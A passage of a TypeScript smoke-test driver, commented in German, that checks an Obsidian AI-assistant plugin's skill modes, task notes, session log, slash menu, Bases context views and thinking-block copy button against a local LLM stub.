                { role: "assistant", content: "", toolCalls: [{ id: "c80", name: "load_skill", arguments: JSON.stringify({ name: "smoke79-a" }) }] },
                { role: "tool", toolCallId: "c80", content: body },
                { role: "assistant", content: "ok" },
              ];
              const regel = () => p.projectionRules()[0]({ name: "load_skill", args: JSON.stringify({ name: "smoke79-a" }) }, body);
              const beschr = regel();
              await p.setSkillMode("smoke79-a", "ganz");
              const ganz = regel();
              await p.setSkillMode("smoke79-a", "aus");
              const aus = regel();
              const imPrompt = (await p.previewSystemPrompt()).includes("smoke79-a");
              const ablehnung = await p.buildTools().run("load_skill", { name: "smoke79-a" });
              await p.views()[0].renderLog();
              const imLog = [...document.querySelectorAll(".koda-log .koda-tool pre")].some((e) => (e.textContent || "").includes("MARKER-A-79"));
              const verfuegbar = ablehnung.ok === false && /smoke79-b/.test(ablehnung.error || "");
              return { beschr, ganz, aus, imPrompt, ablehnung, imLog, verfuegbar };
            `);
            record(P80,
              r80.beschr === null && (r80.ganz ?? "").includes("steht oben im System-Prompt") && (r80.aus ?? "").includes("abgeschaltet")
                && !r80.imPrompt && !r80.ablehnung.ok && /abgeschaltet/.test(r80.ablehnung.error ?? "") && r80.imLog && r80.verfuegbar,
              `Regel bei „Beschreibung“: ${r80.beschr === null ? "Ergebnis bleibt" : "ERSETZT"} · „ganz“: „${(r80.ganz ?? "").slice(0, 40)}“ · „aus“: „${(r80.aus ?? "").slice(0, 52)}“ · Name im Prompt: ${r80.imPrompt} · load_skill: „${(r80.ablehnung.error ?? "").slice(0, 60)}“ · Text im Chat wörtlich: ${r80.imLog}`);
          } catch (error) { abbruch(P80, error); }

          // 81. Die Arbeit wählen.
          try {
            const r81 = await cdp.evaluate<{ modus: string; dropdowns: string[]; tiefe: number; manuell: string[]; imPrompt: string[]; schreibWerkzeug: boolean; hinweise: string[] }>(`
              const p = ${PL};
              await p.setSkillMode("smoke79-a", "beschreibung");
              p.chooseArbeit("Smoke79");
              const t = await p.previewSystemPrompt();
              const imPrompt = ["MARKER-A-79", "MARKER-B-79", "smoke79-b", "tidy-up"].filter((n) => t.includes(n));
              // Der Kontext-Tab zeichnet asynchron (viewModel liest Dateien): auf beide Dropdowns warten, nicht einmal lesen.
              const dropdowns = await new Promise((resolve) => {
                const t0 = Date.now();
                const tick = () => {
                  const v = [...document.querySelectorAll("select.koda-mode")].map((e) => e.value);
                  if ((v.length > 0 && v.every((x) => x === "note")) || Date.now() - t0 > 5000) resolve(v); else setTimeout(tick, 150);
                };
                tick();
              });
              return {
                modus: p.contextMode,
                dropdowns,
                tiefe: p.effectiveContextNow().depth,
                manuell: [...p.contextManual],
                imPrompt,
                schreibWerkzeug: p.currentToolNames().includes("write_skill"),
                hinweise: await p.arbeitHints(),
              };
            `);
            record(P81,
              r81.modus === "note" && r81.dropdowns.length > 0 && r81.dropdowns.every((v) => v === "note") && r81.tiefe === 2
                && JSON.stringify(r81.manuell) === JSON.stringify(["Smoke79Ordner/n1.md", "Smoke79Ordner/sub/n2.md"])
                && JSON.stringify(r81.imPrompt) === JSON.stringify(["MARKER-A-79"]) && !r81.schreibWerkzeug
                && r81.hinweise.some((h) => h.includes("werkzeuge.move_note")) && r81.hinweise.some((h) => h.includes("Nirgends79.md")),
              `Modus ${r81.modus} · Dropdowns ${JSON.stringify(r81.dropdowns)} · Tiefe ${r81.tiefe} · Notizen ${JSON.stringify(r81.manuell)} · im Prompt nur ${JSON.stringify(r81.imPrompt)} · write_skill gesendet: ${r81.schreibWerkzeug} · Hinweise ${r81.hinweise.length}: ${r81.hinweise.map((h) => h.slice(-32)).join(" | ")}`);
          } catch (error) { abbruch(P81, error); }

          // 82. Speichern und der Schalter für den Skill-Hinweis.
          try {
            const r82 = await cdp.evaluate<{ gespeichert: boolean; note: string; overlayLeer: boolean; mitHinweis: string | null; ohneHinweis: number }>(`
              const p = ${PL};
              p.chooseArbeit("Smoke79");
              await p.setSkillMode("smoke79-b", "ganz");
              p.setToolOn("move_note", false);
              const gespeichert = await p.saveArbeit();
              const note = await app.vault.adapter.read("Koda/Arbeiten/Smoke79.md");
              const overlayLeer = Object.keys(p.session.overlay.skills).length === 0 && Object.keys(p.session.overlay.werkzeuge).length === 0;
              const call = { name: "load_skill", args: JSON.stringify({ name: "smoke79-a" }) };
              const mitHinweis = p.projectionRules()[0](call, "x");
              p.settings.skillHintInHistory = false;
              const ohneHinweis = p.projectionRules().length;
              p.settings.skillHintInHistory = true;
              return { gespeichert, note, overlayLeer, mitHinweis, ohneHinweis };
            `);
            const n = r82.note;
            record(P82,
              r82.gespeichert && n.includes("smoke79-b: ganz") && n.includes("smoke79-a: ganz") && n.includes("move_note: aus") && n.includes("write_skill: aus")
                && /übrige-skills: aus/.test(n) && n.includes(ARBEIT_TEXT) && n.trimEnd().endsWith(ARBEIT_TEXT) && r82.overlayLeer
                && (r82.mitHinweis ?? "").includes("steht oben") && r82.ohneHinweis === 0,
              `gespeichert ${r82.gespeichert} · Abweichungen in der Notiz: b ganz ${n.includes("smoke79-b: ganz")}, move_note aus ${n.includes("move_note: aus")} · Text darunter unverändert ${n.trimEnd().endsWith(ARBEIT_TEXT)} · Overlay danach leer ${r82.overlayLeer} · Regel an: ${r82.mitHinweis === null ? "nein" : "ja"}, Schalter aus → ${r82.ohneHinweis} Regeln`);
          } catch (error) { abbruch(P82, error); }

          // 83. Sitzungs-Marke: Frage gegen einen Stub, JSONL, Neuladen, Neues Gespräch.
          const stub83 = await startLlmStub({ models: ["smoke-model"], antwort: () => ({ text: "Smoke-Antwort 83" }) });
          try {
            await setzeModell("smoke-model", stub83.url);
            await cdp.evaluate(`
              const p = ${PL};
              await p.newChat();
              p.chooseArbeit("Smoke79");
              await p.setSkillMode("smoke79-a", "beschreibung");
              p.setToolOn("save_memory", false);
              await p.ask("Smoke 83: Frage");
              return true;`);
            const jsonl = await cdp.evaluate<{ marken: number; arbeit: string | null; werkzeug: string | null; imChat: boolean }>(`
              const p = ${PL};
              const raw = await app.vault.adapter.read(p.manifest.dir + "/sessions/current.jsonl");
              const zeilen = raw.split("\\n").filter((z) => z.trim() !== "").map((z) => JSON.parse(z));
              const marken = zeilen.filter((m) => m.kind === "session");
              return { marken: marken.length, arbeit: marken[0]?.state.arbeit ?? null, werkzeug: marken[0]?.state.overlay.werkzeuge.save_memory ?? null,
                imChat: [...document.querySelectorAll(".koda-log .koda-session")].some((e) => (e.textContent || "").includes("Smoke79")) };`);
            await cdp.evaluate(`await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)}); await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)}); return true;`);
            const zurueck = await pollUntil<{ arbeit: string | null; werkzeug: string | null; manuell: number }>(cdp, `
              const p = ${PL};
              if (!p || !p.session) return null;
              return { arbeit: p.session.arbeit, werkzeug: p.session.overlay.werkzeuge.save_memory ?? null, manuell: p.contextManual.length };`, 10_000, 300);
            const neu = await cdp.evaluate<{ arbeit: string | null; overlay: number; manuell: number; wirksam: string }>(`
              const p = ${PL};
              await p.newChat();
              return { arbeit: p.session.arbeit, overlay: Object.keys(p.session.overlay.werkzeuge).length + Object.keys(p.session.overlay.skills).length,
                manuell: p.contextManual.length, wirksam: p.currentToolNames().includes("save_memory") ? "an" : "aus" };`);
            record(P83,
              jsonl.marken === 1 && jsonl.arbeit === "Smoke79" && jsonl.werkzeug === "aus" && jsonl.imChat
                && zurueck !== null && zurueck.arbeit === "Smoke79" && zurueck.werkzeug === "aus" && zurueck.manuell === 2
                && neu.arbeit === "Smoke79" && neu.overlay === 0 && neu.manuell === 2 && neu.wirksam === "an",
              `Marken im JSONL ${jsonl.marken} (Arbeit ${jsonl.arbeit}, save_memory ${jsonl.werkzeug}) · Zeile im Chat ${jsonl.imChat} · nach Neuladen: Arbeit ${zurueck?.arbeit}, save_memory ${zurueck?.werkzeug}, Notizen ${zurueck?.manuell} · Neues Gespräch: Arbeit ${neu.arbeit}, Overlay-Einträge ${neu.overlay}, Notizen ${neu.manuell}, save_memory wieder ${neu.wirksam}`);
          } catch (error) { abbruch(P83, error); } finally { await stub83.stop(); }

          // 84. „/“-Menü im Eingabefeld.
          try {
            await cdp.evaluate(`const p = ${PL}; if (p.views().length === 0) await p.activateView(); app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")}); return true;`);
            await pause(400);
            const r84 = await cdp.evaluate<{ gruppen: string[]; offen: boolean; gewaehlt: boolean; geleert: boolean; gesendetBeiOffen: number; geschlossenNachEsc: boolean; gesendetBeiZu: string | null; url: boolean }>(`
              const p = ${PL};
              p.chooseArbeit(null);
              await p.readSkills();
              window.__ask84 = [];
              ${attrappe("ask", "async (q) => { window.__ask84.push(q); }")}
              const ta = document.querySelector(".koda-input");
              const box = () => ta.parentElement.querySelector(".okit-suggest");
              const tippe = (text) => { ta.focus(); ta.value = text; ta.setSelectionRange(text.length, text.length); ta.dispatchEvent(new Event("input", { bubbles: true })); };
              const taste = (key) => ta.dispatchEvent(new KeyboardEvent("keydown", { key, bubbles: true, cancelable: true }));
              tippe("/smoke79");
              const gruppen = [...box().querySelectorAll(".okit-suggest-group")].map((e) => e.textContent);
              const offen = box().classList.contains("is-open");
              tippe("/smoke79-a");
              taste("Enter");
              // setSkillMode liest erst die Skill-Dateien (async): auf den Overlay-Eintrag warten.
              let gewaehlt = false;
              for (let i = 0; i < 30 && !gewaehlt; i++) { gewaehlt = p.session.overlay.skills["smoke79-a"] === "ganz"; if (!gewaehlt) await new Promise((r) => setTimeout(r, 100)); }
              const geleert = ta.value === "";
              const gesendetBeiOffen = window.__ask84.length;
              tippe("/smoke79-b");
              taste("Escape");
              const geschlossenNachEsc = !box().classList.contains("is-open");
              tippe("Hallo Smoke 84");
              taste("Enter");
              const gesendetBeiZu = window.__ask84[0] ?? null;
              tippe("https://x/");
              const url = !box().classList.contains("is-open");
              ${raeumeAttrappe("ask")}
              delete window.__ask84;
              return { gruppen, offen, gewaehlt, geleert, gesendetBeiOffen, geschlossenNachEsc, gesendetBeiZu, url };
            `);
            record(P84,
              r84.gruppen.length === 2 && r84.offen && r84.gewaehlt && r84.geleert && r84.gesendetBeiOffen === 0 && r84.geschlossenNachEsc
                && r84.gesendetBeiZu === "Hallo Smoke 84" && r84.url,
              `Gruppen ${JSON.stringify(r84.gruppen)} · offen ${r84.offen} · Enter wählt (Skill auf ganz ${r84.gewaehlt}, Feld leer ${r84.geleert}, gesendet ${r84.gesendetBeiOffen}×) · Escape schließt ${r84.geschlossenNachEsc} · geschlossen sendet „${r84.gesendetBeiZu}“ · URL öffnet nichts ${r84.url}`);
          } catch (error) { abbruch(P84, error); }

          // 85. Regler „Tiefe“ im Kontext-Tab.
          try {
            await cdp.evaluate(`const p = ${PL}; p.chooseArbeit(null); p.setContextMode("note"); app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-context")}); return true;`);
            const vor = await pollUntil<{ eff: number; sett: number }>(cdp, `
              const p = ${PL};
              const plus = [...document.querySelectorAll(".koda-ctx-depth button")].find((b) => b.textContent === "+");
              return plus ? { eff: p.effectiveContextNow().depth, sett: p.settings.contextLinkDepth } : null;`, 8000, 300);
            if (!vor) throw new Error("Regler „Tiefe“ im Kontext-Tab nicht gefunden");
            await cdp.evaluate(`[...document.querySelectorAll(".koda-ctx-depth button")].find((b) => b.textContent === "+").click(); return true;`);
            const nach = await pollUntil<{ eff: number; sett: number }>(cdp, `
              const p = ${PL};
              const d = p.effectiveContextNow().depth;
              return d !== ${vor.eff} ? { eff: d, sett: p.settings.contextLinkDepth } : null;`, 8000, 300);
            record(P85, nach !== null && nach.eff === vor.eff + 1 && nach.sett === vor.sett,
              `wirksame Tiefe ${vor.eff} → ${nach?.eff} · settings.contextLinkDepth ${vor.sett} → ${nach?.sett} (soll unverändert)`);
          } catch (error) { abbruch(P85, error); }
        } finally {
          // Nachlauf: alles abräumen, was dieser Block angelegt hat, und den Zustand wiederherstellen.
          await cdp.evaluate(`
            const p = ${PL};
            const rest = window.__kodaSmoke79;
            for (const pfad of ["Koda/Skills/smoke79-a.md", "Koda/Skills/smoke79-b.md", "Koda/Arbeiten/Smoke79.md", "Smoke79Ordner/n1.md", "Smoke79Ordner/sub/n2.md"]) {
              const f = app.vault.getFileByPath(pfad); if (f) await app.vault.delete(f);
            }
            for (const d of ["Smoke79Ordner/sub", "Smoke79Ordner"]) { const f = app.vault.getFolderByPath(d); if (f) await app.vault.delete(f, true); }
            if (rest) {
              ${raeumeAttrappe("ask")} p.settings.skillHintInHistory = rest.hint;
              await p.newChat();
              p.session = JSON.parse(rest.session);
              delete window.__kodaSmoke79;
            }
            p.refreshArbeiten();
            await p.readSkills();
            return true;
          `).catch(() => undefined);
          void zustand;
        }
      }

      // --- 86–88. Bases-Ansicht „Koda-Kontext“ und Base in der Arbeit (Plan 2, Welle 25) ----
      // Der Treiber setzt jeden Zustand, den er anlegt, VOR dem Lauf zurück (Sitzungszustand, Arbeits-Notizen, offene Base-Tabs) und räumt
      // danach ab. Die Arbeits-Notizen entstehen zur Laufzeit wie in 79–85 (die Fixture trägt keine Arbeiten: sie stünden sonst im „/“-Menü und
      // in den README-Bildern). Die Ansicht selbst ist die Schicht des Hosts: kein Unit-Test sieht sie, nur diese Punkte.
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const pause = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));
        const abbruch = (name: (typeof PUNKTE)[number], error: unknown): void => unmeasured(name, `Abbruch: ${errorMessage(error)}`);
        const P86 = "86. Bases: Übernahme als Tabelle, Default aus dem Lesecode, fehlende Werte leer";
        const P87 = "87. Bases: Übergabeform Notizen schickt die Zeilen im Volltext";
        const P88 = "88. Base in der Arbeit: die Arbeit öffnet die Base und übernimmt sie selbst, eine Ansicht fremden Typs wird mit Hinweis abgelehnt, „Neues Gespräch“ übernimmt frisch";
        const ID_TABELLE = "Notes/Koda context.base · Context table";
        // Die Base der Arbeit hat ZWEI Ansichten (erst eine Tabelle, dann die Koda-Ansicht): nur wenn Obsidian über `#Ansicht` die genannte wählt,
        // kommt der Schnappschuss der zweiten. Mit nur einer Ansicht in der Base bliebe die Frage ungemessen.
        const ID88 = "Notes/Koda two views.base · Second view";
        const basesBlaetter = (): Promise<number> => cdp.evaluate<number>(`return app.workspace.getLeavesOfType("bases").length;`);
        const schliesseBases = (): Promise<unknown> => cdp.evaluate(`for (const l of app.workspace.getLeavesOfType("bases")) l.detach(); return true;`);
        // Öffnet die Base in einem Tab und drückt „Als Kontext übernehmen“, sobald der Knopf bereit ist.
        const adoptFrom = async (pfad: string): Promise<string | null> => {
          await cdp.evaluate(`
            const f = app.vault.getFileByPath(${JSON.stringify(pfad)});
            await app.workspace.getLeaf("tab").openFile(f);
            return true;`);
          const bereit = await pollUntil<boolean>(cdp, `
            const b = document.querySelector(".workspace-leaf.mod-active .koda-bases-view .koda-bases-adopt");
            return b && !b.disabled ? true : null;`, 10_000, 200);
          if (bereit === null) return `Übernehmen-Knopf in ${pfad} nicht binnen 10 s bereit`;
          await cdp.evaluate(`document.querySelector(".workspace-leaf.mod-active .koda-bases-view .koda-bases-adopt").click(); return true;`);
          return null;
        };
        const ARBEIT_OK = ["---", "koda: arbeit", 'base: "Notes/Koda two views.base#Second view"', "---", "Smoke 88.", ""].join("\n");
        const ARBEIT_FALSCH = ["---", "koda: arbeit", 'base: "Notes/Overview.base#All notes"', "---", "Smoke 88 falsch.", ""].join("\n");
        const zustand = { gesichert: false };
        try {
          await cdp.evaluate(`
            const p = ${PL};
            window.__kodaSmoke86 = { session: JSON.stringify(p.session), mode: p.contextMode };
            const ensure = async (d) => { if (!app.vault.getFolderByPath(d)) await app.vault.createFolder(d); };
            const mk = async (path, content) => { const f = app.vault.getFileByPath(path); if (f) await app.vault.modify(f, content); else await app.vault.create(path, content); };
            await ensure("Koda"); await ensure("Koda/Arbeiten");
            await mk("Koda/Arbeiten/Smoke Base.md", ${JSON.stringify(ARBEIT_OK)});
            await mk("Koda/Arbeiten/Smoke Base falsch.md", ${JSON.stringify(ARBEIT_FALSCH)});
            p.chooseArbeit(null);
            p.resetOverlay();
            p.resetContextSelection();
            p.refreshArbeiten();
            return true;`);
          zustand.gesichert = true;
          await schliesseBases();

          // 86 ── Tabelle, Default aus dem Lesecode, fehlender Wert leer.
          let ok86 = false; let detail86 = "";
          try {
            const fehler = await adoptFrom("Notes/Koda context.base");
            if (fehler !== null) throw new Error(fehler);
            const r = await cdp.evaluate<{ bases: { id: string; form: string; rows: number; columns: string[] }[]; text: string; items: string[] }>(`
              const p = ${PL};
              p.setContextMode("workspace");
              const ctx = await p.currentContext();
              return {
                bases: p.contextBases.map((b) => ({ id: b.id, form: b.form, rows: b.rows.length, columns: b.columns })),
                text: ctx?.text ?? "",
                items: (ctx?.items ?? []).map((i) => i.source + ":" + i.kind),
              };`);
            const b = r.bases[0];
            const tabelle = r.text.slice(Math.max(0, r.text.indexOf("## Base:")));
            ok86 = r.bases.length === 1 && b !== undefined && b.id === ID_TABELLE && b.form === "table" && b.rows === 4
              && r.items.includes("base:table") && /\| Notes\/Tools\.md \| Tools \| active \|\s*\|/.test(tabelle) && !/\bnull\b/.test(tabelle);
            detail86 = `Schnappschuss ${b?.id ?? "—"} · Form ${b?.form ?? "—"} · ${String(b?.rows)} Zeilen (soll 4) · Zeile Tools mit leerer Spalte owner: ${String(/\| Notes\/Tools\.md \| Tools \| active \|\s*\|/.test(tabelle))} · Spalten ${b?.columns.join(", ") ?? "—"} · „null“ in der Tabelle: ${String(/\bnull\b/.test(tabelle))}`;
          } catch (error) { abbruch(P86, error); }
          if (detail86 !== "") record(P86, ok86, detail86);

          // 87 ── Übergabeform „Notizen“ (steht im Feld der Ansicht).
          let ok87 = false; let detail87 = "";
          try {
            const fehler = await adoptFrom("Notes/Koda notes.base");
            if (fehler !== null) throw new Error(fehler);
            const r = await cdp.evaluate<{ form: string; items: string[]; hatTabelle: boolean; n: number }>(`
              const p = ${PL};
              p.setContextMode("tabs");
              const ctx = await p.currentContext();
              const notes = p.contextBases.find((b) => b.viewName === "Context notes");
              return {
                form: notes?.form ?? "", n: p.contextBases.length,
                items: (ctx?.items ?? []).map((i) => i.source + ":" + i.path + ":" + i.kind),
                hatTabelle: (ctx?.text ?? "").includes("· Context notes ("),
              };`);
            const baseVolltext = r.items.filter((i) => i.startsWith("base:") && i.endsWith(":full"));
            // Zwei Ansichten nacheinander: beide Schnappschüsse stehen da (ID aus Pfad UND Ansicht), keiner überschreibt den anderen.
            ok87 = r.form === "notes" && r.n === 2 && baseVolltext.length >= 1 && !r.hatTabelle;
            detail87 = `Form ${r.form} · Schnappschüsse ${r.n} (soll 2) · Volltext aus Base: ${baseVolltext.join(", ") || "keiner"} · Tabelle der Notizen-Ansicht im Block: ${String(r.hatTabelle)}`;
          } catch (error) { abbruch(P87, error); }
          if (detail87 !== "") record(P87, ok87, detail87);
          await cdp.evaluate(`const p = ${PL}; p.resetContextSelection(); p.setContextMode("workspace"); return true;`);
          await schliesseBases();

          // 88 ── Base in der Arbeit.
          try {
            // (a) richtige Ansicht: die Arbeit öffnet die Base, die Ansicht übernimmt selbst.
            await cdp.evaluate(`const p = ${PL}; p.chooseArbeit("Smoke Base"); return true;`);
            const a = await pollUntil<{ ids: string[]; pending: boolean; notice: boolean }>(cdp, `
              const p = ${PL};
              const ids = p.contextBases.map((b) => b.id);
              const notice = [...document.querySelectorAll(".notice")].some((n) => n.textContent.includes("aus der Arbeit") || n.textContent.includes("from the task"));
              return ids.includes(${JSON.stringify(ID88)}) ? { ids, pending: p.pendingBase !== null, notice } : null;`, 10_000, 100);
            // (b) Ansicht fremden Typs: kein neuer Tab, Hinweis im Tab.
            await cdp.evaluate(`const p = ${PL}; p.chooseArbeit(null); p.resetContextSelection(); return true;`);
            await schliesseBases();
            const vorher = await basesBlaetter();
            await cdp.evaluate(`const p = ${PL}; p.chooseArbeit("Smoke Base falsch"); return true;`);
            const hinweis = await pollUntil<string[]>(cdp, `
              const h = await ${PL}.arbeitHints();
              return h.some((x) => x.includes("nicht vom Typ") || x.includes("not of type")) ? h : null;`, 10_000, 200);
            await pause(800);
            const nachher = await basesBlaetter();
            const pendingFalsch = await cdp.evaluate<boolean>(`return ${PL}.pendingBase !== null;`);
            // (c) „Neues Gespräch“ mit der Arbeit: die Schnappschüsse des alten Gesprächs sind weg, die Base wird frisch übernommen.
            await cdp.evaluate(`const p = ${PL}; p.chooseArbeit(null); p.resetContextSelection(); return true;`);
            await schliesseBases();
            await cdp.evaluate(`const p = ${PL}; p.chooseArbeit("Smoke Base"); return true;`);
            const erst = await pollUntil<string>(cdp, `const b = ${PL}.contextBases.find((x) => x.id === ${JSON.stringify(ID88)}); return b ? b.takenAt : null;`, 10_000, 100);
            await cdp.evaluate(`await ${PL}.newChat(); return true;`);
            const danach = await pollUntil<{ n: number; takenAt: string; pending: boolean }>(cdp, `
              const p = ${PL};
              const b = p.contextBases.find((x) => x.id === ${JSON.stringify(ID88)});
              return b ? { n: p.contextBases.length, takenAt: b.takenAt, pending: p.pendingBase !== null } : null;`, 10_000, 100);
            const okA = a !== null && a.ids.length === 1 && !a.pending && a.notice;
            const okB = hinweis !== null && nachher === vorher && !pendingFalsch;
            const okC = erst !== null && danach !== null && danach.n === 1 && !danach.pending && danach.takenAt >= erst;
            record(P88, okA && okB && okC,
              `(a) Schnappschuss ${a === null ? "nicht übernommen" : `${a.ids.join(", ")}`} · wartet noch: ${String(a?.pending)} · Notice „aus der Arbeit“: ${String(a?.notice)}`
              + ` · (b) Hinweis ${hinweis === null ? "fehlt" : `„${hinweis.find((x) => x.includes("nicht vom Typ") || x.includes("not of type"))}“`}, Base-Tabs ${vorher} → ${nachher}, wartet noch: ${String(pendingFalsch)}`
              + ` · (c) nach „Neues Gespräch“ ${danach === null ? "nichts" : `${danach.n} Schnappschuss, Stand ${danach.takenAt} (vorher ${erst ?? "—"}), wartet noch: ${String(danach.pending)}`}`);
          } catch (error) { abbruch(P88, error); }
        } catch (error) {
          for (const n of [P86, P87, P88] as const) abbruch(n, error);
        } finally {
          await schliesseBases().catch(() => undefined);
          await cdp.evaluate(`
            const p = ${PL};
            for (const pfad of ["Koda/Arbeiten/Smoke Base.md", "Koda/Arbeiten/Smoke Base falsch.md"]) {
              const f = app.vault.getFileByPath(pfad); if (f) await app.vault.delete(f);
            }
            const rest = window.__kodaSmoke86;
            if (rest) {
              p.chooseArbeit(null);
              p.resetContextSelection();
              p.session = JSON.parse(rest.session);
              p.setContextMode(rest.mode);
              delete window.__kodaSmoke86;
            }
            p.refreshArbeiten();
            return true;`).catch(() => undefined);
          void zustand;
        }
      }

      // --- 89–91. Denkblock nach der Antwort und Kopier-Knopf (Welle 24) ----
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const pause = (ms: number): Promise<void> => new Promise((r) => setTimeout(r, ms));
        const abbruch = (name: (typeof PUNKTE)[number], error: unknown): void => unmeasured(name, `Abbruch: ${errorMessage(error)}`);
        const P89 = "89. Denkblock nach der Antwort: zugeklappt vor der Antwort, mit der Sitzung im JSONL, nie am Draht; der Schalter „Denken aufbewahren“ aus lässt ihn verschwinden";
        const P90 = "90. Denkblock kopierbar während des Stroms (Kit-Knopf): der Klick kopiert den bisherigen Denktext und klappt den Block nicht zu";
        const P91 = "91. Denkblock kopierbar nach der Antwort: der Klick kopiert den ganzen Denktext, quittiert mit is-copied und klappt den Block nicht auf";
        const P100 = "100. Gegenprobe Denkblock kopierbar nach der Antwort: lehnt die Zwischenablage den Schreibversuch ab, quittiert der Knopf nicht";
        const P101 = "101. Gegenprobe Denkblock kopierbar während des Stroms: lehnt die Zwischenablage den Schreibversuch ab, quittiert der Knopf nicht";
        const GEDANKE = "Ich wäge die Quellen ab und prüfe dann den Kontext. GEDANKE-89.";
        const chatZeigen = (): Promise<unknown> => cdp.evaluate(`
          const p = ${PL};
          if (p.views().length === 0) await p.activateView();
          app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")});
          return true;`);
        const saveVorher = await cdp.evaluate<boolean>(`return ${PL}.settings.saveThinking;`);
        const stub89 = await startLlmStub({ models: ["smoke-model"], standard: { reasoning: GEDANKE, text: "Antwort 89." } });
        try {
          await setzeModell("smoke-model", stub89.url);
          await chatZeigen();
          await pause(400);
          await cdp.evaluate(`const p = ${PL}; await p.newChat(); p.settings.saveThinking = true; return true;`);
          await cdp.evaluate(`await ${PL}.ask("Smoke 89: denke nach"); return true;`);
          const erste = await cdp.evaluate<{ n: number; offen: boolean | null; text: string; vorAntwort: boolean; imVerlauf: boolean; imJsonl: boolean }>(`
            const p = ${PL};
            const det = [...document.querySelectorAll(".koda-log details.koda-thinking")];
            const d = det[0];
            const assistant = p.chatLog.filter((m) => m.role === "assistant");
            const raw = await app.vault.adapter.read(p.manifest.dir + "/sessions/current.jsonl");
            const imJsonl = raw.split("\\n").filter((z) => z.trim() !== "").map((z) => JSON.parse(z)).some((m) => m.thinking === ${JSON.stringify(GEDANKE)});
            return {
              n: det.length, offen: d ? d.open : null, text: d?.querySelector("pre")?.textContent ?? "",
              vorAntwort: !!(d && d.nextElementSibling && d.nextElementSibling.classList.contains("koda-assistant")),
              imVerlauf: assistant[assistant.length - 1]?.thinking === ${JSON.stringify(GEDANKE)}, imJsonl,
            };`);

          // 91 und 100. (an der Antwort aus 89) Kopier-Knopf nach dem Antwortende: Baustein der Bruecke (`messeDenkblockKopierbar`), der die
          // Zwischenablage aufzeichnet und den vorgefundenen Deskriptor zurueckstellt; die Gegenprobe lehnt `writeText` ab.
          try {
            const dk = await messeDenkblockKopierbar(cdp, {
              block: ".koda-log details.koda-thinking", knopf: ".koda-log details.koda-thinking .okit-stream-reasoning-copy", enthaelt: "GEDANKE-89", erwartetKnopf: true,
            });
            zeichnePflicht(bilanz, P91, dk.kopie);
            zeichnePflicht(bilanz, P100, dk.gegen);
          } catch (error) { abbruch(P91, error); abbruch(P100, error); }

          // 89 weiter: zweite Frage (Draht ohne Denken), dann der Schalter aus.
          await cdp.evaluate(`await ${PL}.ask("Smoke 89: zweite Frage"); return true;`);
          const chats = stub89.anfragen().filter((a) => a.route === "chat");
          const amDraht = (chats[chats.length - 1]?.body ?? "").includes("GEDANKE-89");
          const nZwei = await cdp.evaluate<number>(`return document.querySelectorAll(".koda-log details.koda-thinking").length;`);
          await cdp.evaluate(`const p = ${PL}; p.settings.saveThinking = false; await p.ask("Smoke 89: ohne Aufbewahren"); for (const v of p.views()) v.renderLog(); return true;`);
          const nOhne = await cdp.evaluate<number>(`return document.querySelectorAll(".koda-log details.koda-thinking").length;`);
          record(P89,
            erste.n === 1 && erste.offen === false && erste.text === GEDANKE && erste.vorAntwort && erste.imVerlauf && erste.imJsonl && !amDraht && nZwei === 2 && nOhne === 2,
            `nach der Antwort ${erste.n} Block, zu: ${erste.offen === false}, Text gleich: ${erste.text === GEDANKE}, vor der Antwort: ${erste.vorAntwort} · im Verlauf ${erste.imVerlauf}, im JSONL ${erste.imJsonl} · Denken im Request der 2. Frage: ${amDraht} (soll nein) · nach 2. Frage ${nZwei} Blöcke · Schalter aus → ${nOhne} (soll 2)`);
        } catch (error) { abbruch(P89, error); abbruch(P91, error); abbruch(P100, error); } finally {
          await cdp.evaluate(`const p = ${PL}; p.settings.saveThinking = ${JSON.stringify(saveVorher)}; await p.newChat(); return true;`).catch(() => undefined);
          await stub89.stop();
        }

        // 90 und 101. Kopier-Knopf WAEHREND des Stroms (der Knopf aus dem Kit-Stream-Bereich). Der Stub haelt die Antwort nach dem letzten Stueck
        // zwoelf Sekunden offen: der Baustein klickt, wartet das Ende der Quittung ab und macht dann die Gegenprobe — ohne diese Haltezeit
        // waere der Strom dazwischen zu Ende und die Gegenprobe „nichts gemessen“.
        const LANG90 = "Ich ueberlege Schritt fuer Schritt, was zu tun ist. ".repeat(12);
        const stub90 = await startLlmStub({ models: ["smoke-model"], takt: 250, nachlaufMs: 12_000, standard: { reasoning: LANG90, laenge: 40, text: "Fertig 90." } });
        try {
          await setzeModell("smoke-model", stub90.url);
          await chatZeigen();
          await cdp.evaluate(`void ${PL}.ask("Smoke 90: denke nach."); return true;`);
          const live = await pollUntil<{ vorher: boolean }>(cdp, `
            const d = document.querySelector(".koda-streaming .okit-stream-reasoning");
            const b = d?.querySelector(".okit-stream-reasoning-copy");
            const pre = d?.querySelector("pre");
            return b && pre && pre.textContent.length > 60 ? { vorher: d.open } : null;`, 10_000, 200);
          if (live !== null) {
            const dk = await messeDenkblockKopierbar(cdp, {
              block: ".koda-streaming .okit-stream-reasoning", knopf: ".koda-streaming .okit-stream-reasoning-copy", enthaelt: "Ich ueberlege Schritt fuer Schritt", erwartetKnopf: true,
            });
            zeichnePflicht(bilanz, P90, dk.kopie);
            zeichnePflicht(bilanz, P101, dk.gegen);
          } else {
            for (const n of [P90, P101] as const) unmeasured(n, "der Denkblock im Strom erschien nicht binnen 10 s — es gibt nichts zu kopieren");
          }
          await pollUntil<boolean>(cdp, `return ${PL}.busy ? null : true;`, 30_000, 200);
        } catch (error) { abbruch(P90, error); abbruch(P101, error); } finally {
          await cdp.evaluate(`await ${PL}.newChat(); return true;`).catch(() => undefined);
          await stub90.stop();
        }
      }

      // --- 125/126. Dateinamen aus dem Modell durch die Richtlinie (Welle 32, obsidian-kit `safeFileName`) ----
      // Gefahren ueber DENSELBEN Weg wie das Modell (`buildTools().run`), im Koda-Ordner (dort fragt kein Dialog). Ohne das Plugin
      // filename-sanitizer gelten die Kit-Regeln: „: “ wird „ — “, „?“ faellt weg. 126 ist die Gegenprobe: ein vorhandener Name wird nie angefasst.
      {
